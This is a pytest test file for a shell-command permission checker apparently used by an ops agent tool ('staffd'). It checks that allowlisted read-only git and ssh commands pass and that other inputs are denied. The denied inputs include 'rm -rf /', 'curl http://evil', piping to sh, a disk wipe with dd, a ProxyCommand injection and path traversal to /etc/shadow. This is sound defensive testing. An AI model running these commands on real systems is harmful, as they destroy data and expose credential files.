from pathlib import Path

import pytest

from staffd.config import PermissionSet, load_config
from staffd.permissions import PermissionDenied, check_shell

POLICY = PermissionSet(shell_allow=["git status*", "launchctl list*"], write_roots=[], external=[])

CONFIG_DIR = Path(__file__).parents[1] / "config"


@pytest.fixture(scope="module")
def ops_policy():
    return load_config(CONFIG_DIR).permissions.roles["ops"]


def test_allowed_command_passes():
    check_shell(POLICY, "git status -sb")


def test_unlisted_command_denied():
    with pytest.raises(PermissionDenied):
        check_shell(POLICY, "curl http://evil")


@pytest.mark.parametrize(
    "cmd",
    [
        "git status; rm -rf /",
        "git status && curl x",
        "git status | sh",
        "git status > f",
        "git status\ncurl http://evil",
        "git status & curl http://evil",
        "git status \\\ncurl http://evil",
        "git status < /etc/passwd",
    ],
)
def test_chaining_denied(cmd):
    with pytest.raises(PermissionDenied):
        check_shell(POLICY, cmd)


@pytest.mark.parametrize(
    "cmd",
    [
        "ssh node-b rm -rf /",
        "ssh node-b dd if=/dev/zero of=/dev/sda",
        "ssh node-b -o ProxyCommand=touch x",
        "git log --output=/tmp/x",
        "git diff --output=/tmp/x",
    ],
)
def test_ops_config_denies_writes_and_local_exec(ops_policy, cmd):
    with pytest.raises(PermissionDenied):
        check_shell(ops_policy, cmd)


@pytest.mark.parametrize(
    "cmd",
    [
        "ssh node-b systemctl status llm-stack",
        "ssh node-b cat /var/log/llm-stack.log",
        "ssh node-b ls /srv/llm-stack",
        "git status -sb",
        "git log --oneline -5",
        "git diff --stat",
    ],
)
def test_ops_config_allows_read_only_commands(ops_policy, cmd):
    check_shell(ops_policy, cmd)


def test_path_traversal_token_is_forbidden():
    import pytest
    from staffd.config import PermissionSet
    from staffd.permissions import PermissionDenied, check_shell

    policy = PermissionSet(shell_allow=["cat /var/log/*"])
    with pytest.raises(PermissionDenied):
        check_shell(policy, "cat /var/log/../../etc/shadow")
